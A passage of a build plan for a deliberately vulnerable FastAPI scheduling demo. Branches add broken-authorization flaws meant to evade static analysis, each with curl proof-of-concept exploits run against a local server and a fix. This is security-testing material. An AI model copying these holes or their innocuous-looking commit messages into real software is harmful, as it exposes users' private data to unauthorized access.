    _invalidate_event_type_owner_cache()
    return et


@router.get("/users/{user_id}/event-types", response_model=list[EventTypeResponse])
def list_user_public_event_types(user_id: int, db: Session = Depends(get_db)):
    return (
        db.query(EventType)
        .filter(EventType.owner_id == user_id, EventType.is_active == True)  # noqa: E712
        .all()
    )


@router.get("/event-types/{event_type_id}/bookings", response_model=list[BookingHostResponse])
def list_event_type_bookings(
    event_type_id: int,
    et: EventType = Depends(require_event_type_accessible),
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    return (
        db.query(Booking)
        .filter(Booking.event_type_id == et.id, Booking.host_id == current_user.id)
        .all()
    )
```

- [ ] **Step 2: Commit**

```bash
git add bola-example/backend/app/routers/event_types.py
git commit -m "Add event types router (CRUD, transfer, listing)"
```

---

### Task 10: Bookings router

**Files:**
- Create: `bola-example/backend/app/routers/bookings.py`

- [ ] **Step 1: Create `bola-example/backend/app/routers/bookings.py`**

```python
from datetime import datetime, timedelta, timezone

from fastapi import APIRouter, Depends, HTTPException
from sqlalchemy.orm import Session

from app.database import get_db
from app.deps import get_current_user, require_booking_host
from app.models import Booking, EventType, ShareLink, User
from app.schemas.booking import (
    BookingCreate,
    BookingHostResponse,
    BookingPublicResponse,
    BookingUpdate,
)

router = APIRouter(prefix="/api/v1", tags=["bookings"])


def load_booking_by_uuid(public_uuid: str, db: Session) -> Booking:
    booking = db.query(Booking).filter(Booking.public_uuid == public_uuid).first()
    if not booking:
        raise HTTPException(status_code=404, detail="Booking not found")
    return booking


@router.post("/event-types/{event_type_id}/bookings", response_model=BookingPublicResponse)
def create_booking(
    event_type_id: int,
    payload: BookingCreate,
    db: Session = Depends(get_db),
):
    et = db.get(EventType, event_type_id)
    if not et or not et.is_active:
        raise HTTPException(status_code=404, detail="Event type not bookable")
    booking = Booking(
        event_type_id=et.id,
        host_id=et.owner_id,
        invitee_email=payload.invitee_email,
        invitee_name=payload.invitee_name,
        scheduled_at=payload.scheduled_at,
    )
    db.add(booking)
    db.flush()
    # Auto-issue a reschedule share link valid for 7 days, created by the host
    link = ShareLink(
        booking_id=booking.id,
        purpose="reschedule",
        expires_at=datetime.now(timezone.utc) + timedelta(days=7),
        created_by=et.owner_id,
    )
    db.add(link)
    db.commit()
    db.refresh(booking)
    return booking


@router.get("/bookings/mine", response_model=list[BookingHostResponse])
def list_my_bookings(
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    return db.query(Booking).filter(Booking.host_id == current_user.id).all()


@router.get("/bookings/{booking_id:int}", response_model=BookingHostResponse)
def get_booking_host_detail(
    booking_id: int,
    booking: Booking = Depends(require_booking_host),
):
    return booking


# IMPORTANT: this catch-all UUID route MUST come last, after /mine and /{booking_id:int}.
# FastAPI/Starlette match in registration order; {public_uuid} matches any string,
# so registering it first would shadow /mine and /{booking_id:int}.
@router.get("/bookings/{public_uuid}", response_model=BookingPublicResponse)
def get_booking_public(public_uuid: str, db: Session = Depends(get_db)):
    return load_booking_by_uuid(public_uuid, db)


@router.patch("/bookings/{booking_id}", response_model=BookingHostResponse)
def update_booking(
    booking_id: int,
    payload: BookingUpdate,
    booking: Booking = Depends(require_booking_host),
    db: Session = Depends(get_db),
):
    for field, value in payload.model_dump(exclude_unset=True).items():
        setattr(booking, field, value)
    db.commit()
    db.refresh(booking)
    return booking


@router.post("/bookings/{booking_id}/cancel")
def cancel_booking(
    booking_id: int,
    booking: Booking = Depends(require_booking_host),
    db: Session = Depends(get_db),
):
    booking.status = "cancelled"
    db.commit()
    return {"cancelled": True}
```

- [ ] **Step 2: Commit**

```bash
git add bola-example/backend/app/routers/bookings.py
git commit -m "Add bookings router (public create/get, host list/get/update/cancel)"
```

---

### Task 11: Share links router

**Files:**
- Create: `bola-example/backend/app/routers/share_links.py`

- [ ] **Step 1: Create `bola-example/backend/app/routers/share_links.py`**

```python
from datetime import datetime, timedelta, timezone

from fastapi import APIRouter, Depends, HTTPException
from sqlalchemy.orm import Session

from app.database import get_db
from app.deps import require_booking_host, require_valid_share_token
from app.models import Booking, ShareLink, User
from app.schemas.booking import BookingPublicResponse
from app.schemas.share_link import (
    RescheduleRequest,
    ShareLinkCreate,
    ShareLinkResponse,
)

router = APIRouter(prefix="/api/v1", tags=["share-links"])


@router.post("/bookings/{booking_id}/share-links", response_model=ShareLinkResponse)
def create_share_link(
    booking_id: int,
    payload: ShareLinkCreate,
    booking: Booking = Depends(require_booking_host),
    db: Session = Depends(get_db),
):
    if payload.purpose not in ("view", "cancel", "reschedule"):
        raise HTTPException(status_code=422, detail="Invalid purpose")
    link = ShareLink(
        booking_id=booking.id,
        purpose=payload.purpose,
        expires_at=datetime.now(timezone.utc) + timedelta(minutes=payload.expires_in_minutes),
        created_by=booking.host_id,
    )
    db.add(link)
    db.commit()
    db.refresh(link)
    return link


@router.get("/share/{token}", response_model=BookingPublicResponse)
def get_share_target(token: str, db: Session = Depends(get_db)):
    link = require_valid_share_token(token, "view", db)
    booking = db.get(Booking, link.booking_id)
    if not booking:
        raise HTTPException(status_code=404, detail="Booking not found")
    return booking


@router.post("/share/{token}/reschedule", response_model=BookingPublicResponse)
def reschedule_via_share(
    token: str,
    payload: RescheduleRequest,
    db: Session = Depends(get_db),
):
    link = require_valid_share_token(token, "reschedule", db)
    booking = db.get(Booking, link.booking_id)
    if not booking:
        raise HTTPException(status_code=404, detail="Booking not found")
    booking.scheduled_at = payload.new_time
    booking.status = "rescheduled"
    link.used_at = datetime.now(timezone.utc)
    db.commit()
    db.refresh(booking)
    return booking


@router.post("/share/{token}/cancel")
def cancel_via_share(token: str, db: Session = Depends(get_db)):
    link = require_valid_share_token(token, "cancel", db)
    booking = db.get(Booking, link.booking_id)
    if not booking:
        raise HTTPException(status_code=404, detail="Booking not found")
    booking.status = "cancelled"
    link.used_at = datetime.now(timezone.utc)
    db.commit()
    return {"cancelled": True}
```

- [ ] **Step 2: Commit**

```bash
git add bola-example/backend/app/routers/share_links.py
git commit -m "Add share links router (issue, view, reschedule, cancel)"
```

---

### Task 12: Wire up `main.py` and verify it boots

**Files:**
- Create: `bola-example/backend/app/main.py`

- [ ] **Step 1: Create `bola-example/backend/app/main.py`**

```python
from fastapi import FastAPI

from app.config import settings
from app.database import init_db
from app.routers import auth, bookings, event_types, orgs, share_links

settings.validate()

app = FastAPI(title="bola-example", version="0.1.0")

init_db()

app.include_router(auth.router)
app.include_router(orgs.router)
app.include_router(event_types.router)
app.include_router(bookings.router)
app.include_router(share_links.router)


@app.get("/health")
def health() -> dict:
    return {"status": "healthy"}
```

- [ ] **Step 2: Set up venv, env, and verify boot**

```bash
cd /Users/ali/projects/fortiplex/vulnerable-demo-projects/bola-example/backend
python -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt
cp .env.example .env
# Replace JWT_SECRET in .env with a random 32+ char string:
python -c "import secrets; print(secrets.token_urlsafe(48))" \
  | xargs -I{} sed -i.bak "s|JWT_SECRET=.*|JWT_SECRET={}|" .env && rm .env.bak
uvicorn app.main:app --port 8000 &
UVICORN_PID=$!
sleep 2
curl -s http://127.0.0.1:8000/health
echo
curl -s http://127.0.0.1:8000/openapi.json | python -c "import sys, json; d = json.load(sys.stdin); print('routes:', sorted(d['paths'].keys()))"
kill $UVICORN_PID
```

Expected: `{"status":"healthy"}` and a list of all `/api/v1/...` routes including `/api/v1/auth/login`, `/api/v1/orgs`, `/api/v1/event-types`, `/api/v1/bookings/{public_uuid}`, `/api/v1/share/{token}`.

- [ ] **Step 3: Commit**

```bash
cd /Users/ali/projects/fortiplex/vulnerable-demo-projects
git add bola-example/backend/app/main.py
git commit -m "Wire up main.py with all routers; smoke-tested boot"
```

---

### Task 13: Seed data script

**Files:**
- Create: `bola-example/backend/seed_data.py`

- [ ] **Step 1: Create `bola-example/backend/seed_data.py`**

```python
"""Reset bola.db and create demo users, orgs, event types, bookings."""
import os
from datetime import datetime, timedelta, timezone

from app.auth.passwords import hash_password
from app.database import Base, SessionLocal, engine, init_db
from app.models import Booking, EventType, Membership, Org, ShareLink, User

DB_PATH = "bola.db"

if os.path.exists(DB_PATH):
    os.remove(DB_PATH)

Base.metadata.drop_all(bind=engine)
init_db()

db = SessionLocal()
try:
    pw = hash_password("demo1234")
    alice = User(email="alice@acme.test", password_hash=pw, full_name="Alice Acme")
    bob = User(email="bob@acme.test", password_hash=pw, full_name="Bob Acme")
    eve = User(email="eve@acme.test", password_hash=pw, full_name="Eve Acme")
    carol = User(email="carol@initech.test", password_hash=pw, full_name="Carol Initech")
    dave = User(email="dave@initech.test", password_hash=pw, full_name="Dave Initech")
    db.add_all([alice, bob, eve, carol, dave])
    db.flush()

    acme = Org(name="Acme", slug="acme")
    initech = Org(name="Initech", slug="initech")
    db.add_all([acme, initech])
    db.flush()

    db.add_all([
        Membership(user_id=alice.id, org_id=acme.id, role="owner"),
        Membership(user_id=bob.id, org_id=acme.id, role="member"),
        Membership(user_id=eve.id, org_id=acme.id, role="member"),
        Membership(user_id=carol.id, org_id=initech.id, role="owner"),
        Membership(user_id=dave.id, org_id=initech.id, role="admin"),
    ])

    alice_personal = EventType(
        owner_id=alice.id, org_id=None, slug="30min-intro",
        title="30-min intro", duration_min=30, description="Quick chat",
    )
    carol_personal = EventType(
        owner_id=carol.id, org_id=None, slug="60min-consult",
        title="60-min consult", duration_min=60, description="Deep dive",
    )
    acme_team = EventType(
        owner_id=alice.id, org_id=acme.id, slug="team-demo",
        title="Acme team demo", duration_min=45, description="Team product walk-through",
    )
    initech_team = EventType(
        owner_id=carol.id, org_id=initech.id, slug="support-call",
        title="Initech support call", duration_min=30, description="Customer support",
    )
    db.add_all([alice_personal, carol_personal, acme_team, initech_team])
    db.flush()

    soon = datetime.now(timezone.utc) + timedelta(days=2)

    # Eve hosts a confidential booking on Acme's team event type (used by branch 2 PoC)
    eve_team_booking = Booking(
        event_type_id=acme_team.id,
        host_id=eve.id,
        invitee_email="bigclient@example.com",
        invitee_name="Big Client",
        scheduled_at=soon,
        notes="Confidential pricing discussion",
    )
    # Alice's own booking (general scenery)
    alice_booking = Booking(
        event_type_id=alice_personal.id,
        host_id=alice.id,
        invitee_email="someone@example.com",
        invitee_name="Someone",
        scheduled_at=soon + timedelta(hours=3),
        notes="",
    )
    # Carol's booking (used by branch 1 + share-token branches)
    carol_booking = Booking(
        event_type_id=carol_personal.id,
        host_id=carol.id,
        invitee_email="vip@example.com",
        invitee_name="VIP Customer",
        scheduled_at=soon + timedelta(days=1),
        notes="VIP customer renewal — DO NOT LEAK",
    )
    db.add_all([eve_team_booking, alice_booking, carol_booking])
    db.flush()

    # Issue auto-reschedule share link for carol's booking (used by branch 5 PoC)
    db.add(ShareLink(
        booking_id=carol_booking.id,
        purpose="reschedule",
        expires_at=datetime.now(timezone.utc) + timedelta(days=7),
        created_by=carol.id,
    ))

    db.commit()
    print("Seed complete.")
    print("Demo users (password: demo1234):")
    for u in [alice, bob, eve, carol, dave]:
        print(f"  {u.email}")
finally:
    db.close()
```

- [ ] **Step 2: Run seed and verify**

```bash
cd /Users/ali/projects/fortiplex/vulnerable-demo-projects/bola-example/backend
source .venv/bin/activate
python seed_data.py
```

Expected:
```
Seed complete.
Demo users (password: demo1234):
  alice@acme.test
  bob@acme.test
  eve@acme.test
  carol@initech.test
  dave@initech.test
```

- [ ] **Step 3: Commit**

```bash
cd /Users/ali/projects/fortiplex/vulnerable-demo-projects
git add bola-example/backend/seed_data.py
git commit -m "Add seed_data.py with demo users, orgs, event types, and bookings"
```

---

### Task 14: End-to-end smoke test of clean base

**Files:** none (manual verification only)

- [ ] **Step 1: Start the server**

```bash
cd /Users/ali/projects/fortiplex/vulnerable-demo-projects/bola-example/backend
source .venv/bin/activate
python seed_data.py
uvicorn app.main:app --port 8000 &
UVICORN_PID=$!
sleep 2
```

- [ ] **Step 2: Login as Alice and call `/me`**

```bash
ALICE_TOKEN=$(curl -s -X POST http://127.0.0.1:8000/api/v1/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"alice@acme.test","password":"demo1234"}' \
  | python -c "import sys, json; print(json.load(sys.stdin)['access_token'])")
echo "Alice token: $ALICE_TOKEN"
curl -s http://127.0.0.1:8000/api/v1/auth/me \
  -H "Authorization: Bearer $ALICE_TOKEN"
echo
```

Expected: prints token, then `{"id":1,"email":"alice@acme.test","full_name":"Alice Acme"}`.

- [ ] **Step 3: List Alice's orgs**

```bash
curl -s http://127.0.0.1:8000/api/v1/orgs \
  -H "Authorization: Bearer $ALICE_TOKEN"
echo
```

Expected: array including `Acme`.

- [ ] **Step 4: List Alice's bookings**

```bash
curl -s http://127.0.0.1:8000/api/v1/bookings/mine \
  -H "Authorization: Bearer $ALICE_TOKEN"
echo
```

Expected: array containing Alice's own booking (the one against `30min-intro`).

- [ ] **Step 5: Login as Bob; verify Bob CANNOT see Eve's booking via `/event-types/{acme_team_id}/bookings`**

```bash
BOB_TOKEN=$(curl -s -X POST http://127.0.0.1:8000/api/v1/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"bob@acme.test","password":"demo1234"}' \
  | python -c "import sys, json; print(json.load(sys.stdin)['access_token'])")
ACME_TEAM_ET_ID=$(curl -s http://127.0.0.1:8000/api/v1/users/1/event-types \
  | python -c "import sys, json; ets=json.load(sys.stdin); team=[e for e in ets if e['slug']=='team-demo']; print(team[0]['id'] if team else 'none')")
# Note: team-demo is owned by Alice; Bob is a peer member.
curl -s "http://127.0.0.1:8000/api/v1/event-types/$ACME_TEAM_ET_ID/bookings" \
  -H "Authorization: Bearer $BOB_TOKEN"
echo
```

Expected on the **clean** base: empty array `[]` (Bob is not the host of any booking on this event type — clean code filters by `host_id == current_user.id`). On `bola/parent-only-auth`, this returns Eve's confidential booking.

- [ ] **Step 6: Stop the server**

```bash
kill $UVICORN_PID
```

- [ ] **Step 7: No code change in this task; commit nothing.**

If any of the curl outputs above failed, return to the corresponding earlier task and fix.

---

### Task 15: Top-level CLAUDE.md update; finalize Phase 1

**Files:**
- Modify: `CLAUDE.md` (the top-level one; insert a row in the subprojects table and add a setup line)

- [ ] **Step 1: Add `bola-example/` row to the top-level subprojects table**

In `/Users/ali/projects/fortiplex/vulnerable-demo-projects/CLAUDE.md`, locate the subprojects table:

```markdown
| `realistic-juice-shop/` | Vue 3 + Hono + Prisma 7 (Node 20+) | ... | `realistic-juice-shop/CLAUDE.md` |
```

Insert immediately after that row:

```markdown
| `bola-example/` | FastAPI + SQLAlchemy + SQLite, JWT auth | Calendly-for-Teams scheduling backend; vuln branches each introduce one SAST-evading BOLA pattern | `bola-example/CLAUDE.md` |
```

- [ ] **Step 2: Add a "Working in a subproject" bullet for bola-example**

In the same file, locate the "Working in a subproject" section and insert this bullet (matching the formatting of the surrounding bullets):

```markdown
- `bola-example/backend/`: `python seed_data.py` to create the SQLite DB and demo users, then `uvicorn app.main:app --reload`. SQLite file `bola.db` is gitignored. Five `bola/*` branches each introduce one BOLA vulnerability — see `bola-example/README.md` for the index.
```

- [ ] **Step 3: Verify the file still parses cleanly**

```bash
grep -c "bola-example" /Users/ali/projects/fortiplex/vulnerable-demo-projects/CLAUDE.md
```

Expected: at least `2`.

- [ ] **Step 4: Commit**

```bash
git add CLAUDE.md
git commit -m "Add bola-example to top-level CLAUDE.md subprojects table"
```

---

## Phase 2 — Vulnerability branches

Each branch is created off `bola-example/scaffold` directly. Each adds:
1. The vulnerability change (1–3 lines).
2. A `docs/vulnerabilities/<slug>.md` PoC writeup.

After all five vuln branches exist, Task 21 creates the convenience `bola/all` branch.

> **Pre-Phase-2 sanity check:** `git branch --show-current` should print `bola-example/scaffold` and `git status` should be clean. If not, stop and resolve before continuing.

### Task 16: Branch `bola/uuid-slug-skip`

**Files:**
- Modify: `bola-example/backend/app/routers/bookings.py`
- Create: `bola-example/docs/vulnerabilities/uuid-slug-skip.md`

- [ ] **Step 1: Create branch**

```bash
cd /Users/ali/projects/fortiplex/vulnerable-demo-projects
git checkout bola-example/scaffold
git checkout -b bola/uuid-slug-skip
```

- [ ] **Step 2: Add the vulnerable endpoint to `bola-example/backend/app/routers/bookings.py`**

Append to the end of the file (after the existing `cancel_booking` handler):

```python


# Host-side admin convenience: look up a booking by its public share UUID.
# UUID is unguessable, only the booking parties have it.
@router.get("/bookings/by-uuid/{public_uuid}/details", response_model=BookingHostResponse)
def get_booking_by_uuid_admin(public_uuid: str, db: Session = Depends(get_db)):
    return load_booking_by_uuid(public_uuid, db)
```

- [ ] **Step 3: Commit the vuln**

```bash
git add bola-example/backend/app/routers/bookings.py
git commit -m "Add by-uuid host-detail endpoint (uses UUID-as-capability)"
```

- [ ] **Step 4: Create `bola-example/docs/vulnerabilities/uuid-slug-skip.md`**

```markdown
# `bola/uuid-slug-skip` — UUID-as-capability

## The bug

`GET /api/v1/bookings/by-uuid/{public_uuid}/details` returns the **host-side** booking
schema (with `notes`, `invitee_email`, `host_id`) without authenticating the caller.
The endpoint reuses the same `load_booking_by_uuid()` helper as the legitimate public
invitee endpoint, but returns more fields. The implicit assumption: "the UUID is
unguessable, only the booking parties have it."

## Why static analysis misses it

The data path is identical to a known-safe public endpoint. Only the response schema
differs. Detecting this requires understanding that UUIDs are **not** capabilities — they
leak via ICS exports, server logs, calendar shares, browser referrer headers, and email
forwarding. Conventional SAST has no notion of "this field is sensitive only when leaked
out-of-band." AI SAST may also miss it because the function looks like a legitimate
admin lookup.

## PoC

(server running at 127.0.0.1:8000; seed_data.py has been run)

```bash
# Carol logs in and lists her bookings to grab a UUID
CAROL_TOKEN=$(curl -s -X POST http://127.0.0.1:8000/api/v1/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"carol@initech.test","password":"demo1234"}' \
  | python -c "import sys, json; print(json.load(sys.stdin)['access_token'])")
VICTIM_UUID=$(curl -s http://127.0.0.1:8000/api/v1/bookings/mine \
  -H "Authorization: Bearer $CAROL_TOKEN" \
  | python -c "import sys, json; print(json.load(sys.stdin)[0]['public_uuid'])")
echo "Carol's booking UUID: $VICTIM_UUID"

# Suppose Eve obtains this UUID (leaked ICS file, email forward, log scrape).
# She is unauthenticated and not in Initech.
curl -s "http://127.0.0.1:8000/api/v1/bookings/by-uuid/$VICTIM_UUID/details"
```

Expected (vulnerable): full host-side response including
`"notes":"VIP customer renewal — DO NOT LEAK"` and `"invitee_email":"vip@example.com"`.

On `main`, this endpoint does not exist — the request returns `404`.

## Fix

Add `current_user: User = Depends(get_current_user)` and require
`booking.host_id == current_user.id`. UUIDs in URLs should never be treated as
authorization tokens.
```

- [ ] **Step 5: Commit the writeup**

```bash
git add bola-example/docs/vulnerabilities/uuid-slug-skip.md
git commit -m "Add PoC writeup for bola/uuid-slug-skip"
```

- [ ] **Step 6: Verify the PoC**

```bash
cd bola-example/backend
source .venv/bin/activate
python seed_data.py
uvicorn app.main:app --port 8000 &
UVICORN_PID=$!
sleep 2

CAROL_TOKEN=$(curl -s -X POST http://127.0.0.1:8000/api/v1/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"carol@initech.test","password":"demo1234"}' \
  | python -c "import sys, json; print(json.load(sys.stdin)['access_token'])")
VICTIM_UUID=$(curl -s http://127.0.0.1:8000/api/v1/bookings/mine \
  -H "Authorization: Bearer $CAROL_TOKEN" \
  | python -c "import sys, json; print(json.load(sys.stdin)[0]['public_uuid'])")
curl -s "http://127.0.0.1:8000/api/v1/bookings/by-uuid/$VICTIM_UUID/details"
echo

kill $UVICORN_PID
cd /Users/ali/projects/fortiplex/vulnerable-demo-projects
```

Expected: response contains `"notes":"VIP customer renewal — DO NOT LEAK"`.

---

### Task 17: Branch `bola/parent-only-auth`

**Files:**
- Modify: `bola-example/backend/app/routers/event_types.py`
- Create: `bola-example/docs/vulnerabilities/parent-only-auth.md`

- [ ] **Step 1: Create branch**

```bash
cd /Users/ali/projects/fortiplex/vulnerable-demo-projects
git checkout bola-example/scaffold
git checkout -b bola/parent-only-auth
```

- [ ] **Step 2: Modify the listing handler in `bola-example/backend/app/routers/event_types.py`**

Locate the `list_event_type_bookings` handler and remove the `host_id` filter so the query becomes:

```python
@router.get("/event-types/{event_type_id}/bookings", response_model=list[BookingHostResponse])
def list_event_type_bookings(
    event_type_id: int,
    et: EventType = Depends(require_event_type_accessible),
    db: Session = Depends(get_db),
):
    # Org members can see all bookings on a team event type so they can coordinate scheduling.
    return db.query(Booking).filter(Booking.event_type_id == et.id).all()
```

(The `current_user` parameter is also dropped since the handler no longer references it.)

- [ ] **Step 3: Commit the vuln**

```bash
git add bola-example/backend/app/routers/event_types.py
git commit -m "Drop host_id filter from event-type bookings listing for team coordination"
```

- [ ] **Step 4: Create `bola-example/docs/vulnerabilities/parent-only-auth.md`**

```markdown
# `bola/parent-only-auth` — parent authorized, children unfiltered

## The bug

`GET /api/v1/event-types/{id}/bookings` is gated by `require_event_type_accessible`,
which correctly verifies the caller is a member of the event_type's org (or its owner).
The handler then returns **all** bookings on that event_type — without filtering by
`host_id`. Any non-admin org member can read peer members' confidential bookings.

## Why static analysis misses it

An authorization dependency is present and behaves correctly: it verifies the
caller can *see* the parent (event_type). The missing predicate ("but only your own
children") is a semantic intent that depends on the product model (team members are
peers, not collaborators). Conventional SAST sees a permission check and a query;
AI SAST may rationalize the open listing as "team visibility."

## PoC

```bash
# Bob logs in (regular member of Acme, not admin)
BOB_TOKEN=$(curl -s -X POST http://127.0.0.1:8000/api/v1/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"bob@acme.test","password":"demo1234"}' \
  | python -c "import sys, json; print(json.load(sys.stdin)['access_token'])")

# Find Acme's team-demo event type (owned by Alice, member-accessible)
ET_ID=$(curl -s http://127.0.0.1:8000/api/v1/users/1/event-types \
  | python -c "import sys, json; ets=json.load(sys.stdin); print(next(e['id'] for e in ets if e['slug']=='team-demo'))")

# Bob lists bookings — vulnerable version returns Eve's confidential booking
curl -s "http://127.0.0.1:8000/api/v1/event-types/$ET_ID/bookings" \
  -H "Authorization: Bearer $BOB_TOKEN"
```

Expected (vulnerable): JSON array containing Eve's booking with `notes:"Confidential pricing discussion"`.

On `main`: empty array `[]`.

## Fix

Restore the `host_id == current_user.id` filter, OR, if true team visibility is the
product intent, gate the unfiltered view on `role IN (owner, admin)` and ensure peer
members get the filtered view.
```

- [ ] **Step 5: Commit the writeup**

```bash
git add bola-example/docs/vulnerabilities/parent-only-auth.md
git commit -m "Add PoC writeup for bola/parent-only-auth"
```

- [ ] **Step 6: Verify the PoC** (curl flow as in the writeup; expected = Eve's booking visible to Bob)

---

### Task 18: Branch `bola/cached-owner`

**Files:**
- Modify: `bola-example/backend/app/routers/event_types.py`
- Create: `bola-example/docs/vulnerabilities/cached-owner.md`

- [ ] **Step 1: Create branch**

```bash
cd /Users/ali/projects/fortiplex/vulnerable-demo-projects
git checkout bola-example/scaffold
git checkout -b bola/cached-owner
```

- [ ] **Step 2: Modify the transfer handler in `bola-example/backend/app/routers/event_types.py`**

Locate the `transfer_event_type` handler. Remove the call to `_invalidate_event_type_owner_cache()`:

```python
@router.post("/event-types/{event_type_id}/transfer", response_model=EventTypeResponse)
def transfer_event_type(
    event_type_id: int,
    payload: EventTypeTransferRequest,
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    et = db.get(EventType, event_type_id)
    if not et:
        raise HTTPException(status_code=404, detail="Event type not found")
    if et.owner_id != current_user.id:
        raise HTTPException(status_code=403, detail="Only the current owner can transfer")
    new_owner = db.get(User, payload.new_owner_id)
    if not new_owner:
        raise HTTPException(status_code=404, detail="Target user not found")
    et.owner_id = payload.new_owner_id
    db.commit()
    db.refresh(et)
    # Cache invalidation is handled by the next PATCH; transfer is a rare admin op
    return et
```

- [ ] **Step 3: Commit the vuln**

```bash
git add bola-example/backend/app/routers/event_types.py
git commit -m "Skip cache invalidation on transfer (rare admin op, handled by next PATCH)"
```

- [ ] **Step 4: Create `bola-example/docs/vulnerabilities/cached-owner.md`**

```markdown
# `bola/cached-owner` — stale ownership cache

## The bug

`app/deps.py` has an `@lru_cache` on `_get_event_type_owner(event_type_id)` used by
`require_event_type_owner_or_org_admin`. `PATCH /event-types/{id}` correctly calls
`_invalidate_event_type_owner_cache()`. The new `POST /event-types/{id}/transfer`
endpoint **does not**. After a transfer, the previous owner retains modify access until
the cache TTL expires or the process restarts.

## Why static analysis misses it

Every authorization helper is correct in isolation. Detection requires correlating two
separate handlers via a shared cache and reasoning that ownership-changing operations
must invalidate the cache. This kind of cross-handler invariant is among the hardest
bug classes for both classical SAST (no global state model) and AI SAST (the cache
function looks legitimate; the missing call is in a different file).

## PoC

```bash
# Alice creates an event type, then transfers it to Bob; meanwhile she retains delete access.
ALICE_TOKEN=$(curl -s -X POST http://127.0.0.1:8000/api/v1/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"alice@acme.test","password":"demo1234"}' \
  | python -c "import sys, json; print(json.load(sys.stdin)['access_token'])")

# Create
NEW_ET=$(curl -s -X POST http://127.0.0.1:8000/api/v1/event-types \
  -H "Authorization: Bearer $ALICE_TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"slug":"transferable","title":"Transferable","duration_min":15}')
ET_ID=$(echo "$NEW_ET" | python -c "import sys, json; print(json.load(sys.stdin)['id'])")

# Look up first authorization (warms cache: owner=alice)
curl -s -o /dev/null -w "%{http_code}\n" \
  -X PATCH "http://127.0.0.1:8000/api/v1/event-types/$ET_ID" \
  -H "Authorization: Bearer $ALICE_TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"title":"Initial"}'    # 200

# Transfer to Bob (id=2)
curl -s -X POST "http://127.0.0.1:8000/api/v1/event-types/$ET_ID/transfer" \
  -H "Authorization: Bearer $ALICE_TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"new_owner_id":2}'

# Alice still has access (cache says she's owner) — vulnerable
curl -s -o /dev/null -w "After transfer, Alice DELETE: %{http_code}\n" \
  -X DELETE "http://127.0.0.1:8000/api/v1/event-types/$ET_ID" \
  -H "Authorization: Bearer $ALICE_TOKEN"
```

Expected (vulnerable): final response is `200`. Restart the uvicorn process, repeat the
DELETE — you'll get `403`.

On `main`: final response is `403` immediately after transfer.

## Fix

Add `_invalidate_event_type_owner_cache()` after `db.commit()` in the transfer handler
(or, better, replace the LRU with a model-driven check that doesn't cache mutable state).
```

- [ ] **Step 5: Commit the writeup**

```bash
git add bola-example/docs/vulnerabilities/cached-owner.md
git commit -m "Add PoC writeup for bola/cached-owner"
```

- [ ] **Step 6: Verify the PoC** (curl flow as in writeup; before-transfer DELETE = 200, after-restart = 403)

---

### Task 19: Branch `bola/composite-key-mismatch`

**Files:**
- Modify: `bola-example/backend/app/routers/event_types.py`
- Create: `bola-example/docs/vulnerabilities/composite-key-mismatch.md`

- [ ] **Step 1: Create branch**

```bash
cd /Users/ali/projects/fortiplex/vulnerable-demo-projects
git checkout bola-example/scaffold
git checkout -b bola/composite-key-mismatch
```

- [ ] **Step 2: Modify `update_org_event_type` in `bola-example/backend/app/routers/event_types.py`**

Locate the `update_org_event_type` handler and **remove** the `et.org_id != org_id` cross-check. The handler should look like:

```python
@router.patch("/orgs/{org_id}/event-types/{event_type_id}", response_model=EventTypeResponse)
def update_org_event_type(
    org_id: int,
    event_type_id: int,
    payload: EventTypeUpdate,
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    membership = (
        db.query(Membership)
        .filter(Membership.org_id == org_id, Membership.user_id == current_user.id)
        .first()
    )
    if not membership:
        raise HTTPException(status_code=404, detail="Org not found")
    if membership.role not in ("owner", "admin"):
        raise HTTPException(status_code=403, detail="Admin role required")
    et = db.get(EventType, event_type_id)
    if not et:
        raise HTTPException(status_code=404, detail="Event type not found")
    for field, value in payload.model_dump(exclude_unset=True).items():
        setattr(et, field, value)
    db.commit()
    db.refresh(et)
    _invalidate_event_type_owner_cache()
    return et
```

- [ ] **Step 3: Commit the vuln**

```bash
git add bola-example/backend/app/routers/event_types.py
git commit -m "Simplify scoped update handler (admin role check is sufficient)"
```

- [ ] **Step 4: Create `bola-example/docs/vulnerabilities/composite-key-mismatch.md`**

```markdown
# `bola/composite-key-mismatch` — scoped path with unverified resource scope

## The bug

`PATCH /api/v1/orgs/{org_id}/event-types/{event_type_id}` checks that the caller is an
admin of `org_id`. But it then loads the event_type by `id` alone and updates it —
**without verifying** `event_type.org_id == org_id`. An admin of Org A can mutate any
event_type, including event_types belonging to Org B, by passing
`/orgs/{A}/event-types/{B-event-type-id}`.

## Why static analysis misses it

Every authorization helper is called and behaves correctly in isolation. The bug is the
unenforced consistency between two unrelated path parameters — pure semantic intent.
SAST has no model of "scoped routes must verify the resource belongs to the scope."
AI SAST also tends to miss this: the role check is present, the resource lookup is
present, and there's no anomalous-looking code.

## PoC

```bash
# Alice (admin/owner of Acme) targets Initech's support-call event type.
ALICE_TOKEN=$(curl -s -X POST http://127.0.0.1:8000/api/v1/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"alice@acme.test","password":"demo1234"}' \
  | python -c "import sys, json; print(json.load(sys.stdin)['access_token'])")

# Find Acme org id (Alice is owner of Acme)
ACME_ID=$(curl -s http://127.0.0.1:8000/api/v1/orgs \
  -H "Authorization: Bearer $ALICE_TOKEN" \
  | python -c "import sys, json; print(next(o['id'] for o in json.load(sys.stdin) if o['slug']=='acme'))")

# Find Initech's support-call event type id (owner_id = Carol = 4)
INITECH_ET=$(curl -s http://127.0.0.1:8000/api/v1/users/4/event-types \
  | python -c "import sys, json; print(next(e['id'] for e in json.load(sys.stdin) if e['slug']=='support-call'))")

# Disable Initech's bookable event type by routing through Acme's scope
curl -s -X PATCH "http://127.0.0.1:8000/api/v1/orgs/$ACME_ID/event-types/$INITECH_ET" \
  -H "Authorization: Bearer $ALICE_TOKEN" \
